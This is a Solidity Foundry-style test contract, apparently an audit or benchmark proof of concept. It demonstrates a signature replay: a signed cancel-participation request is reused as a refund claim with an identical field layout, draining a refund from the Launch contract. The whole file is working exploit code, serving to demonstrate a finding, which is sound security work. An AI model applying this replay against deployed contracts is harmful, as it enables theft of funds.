// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_254_L02_r2 is ExhibitHarness {
    function _setup() internal {
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();

        // Signer signs a CancelParticipationRequest for user1's participation
        CancelParticipationRequest memory cancelReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: bytes32(uint256(1)),
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        // Group completes
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        _attacker(user1);
        _victim(address(launch));

        // Replay the cancel signature as a ClaimRefundRequest (identical field layout)
        ClaimRefundRequest memory refundReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });

        uint256 balBefore = currency.balanceOf(user1);
        vm.prank(user1);
        launch.claimRefund(refundReq, cancelSig);
        uint256 refunded = currency.balanceOf(user1) - balBefore;
        assertEq(refunded, 1000 * 10 ** 18, "replay refund failed");
    }
}
